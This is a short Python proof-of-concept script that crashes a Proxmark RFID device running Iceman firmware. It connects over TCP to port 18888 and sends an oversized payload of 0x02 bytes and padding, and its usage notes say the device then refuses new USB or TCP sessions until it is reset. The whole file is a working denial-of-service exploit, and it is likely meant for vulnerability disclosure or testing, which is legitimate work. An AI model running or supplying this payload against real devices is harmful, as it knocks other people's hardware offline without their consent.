#! /usr/bin/python3

import socket
import sys

'''Usage:
      python3 proxmark5-crash.py <TARGET IP>

    - 544 bytes minimum
    - New sessions over usb or tcp will fail until the device is reset
    - Tested on Iceman/master/v4.23346-1385-g35705e051-suspect 2026-12-08 10:16:42 bee371a2e
'''
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(1)
s.connect((sys.argv[1], 18888))

badchar = chr(0x02)
payload = f"{badchar}" * 4 + "A"  * 540
payload = payload.encode('latin-1')

print(f"Sending payload: {ascii(badchar)}")
s.send(payload)

s.close()
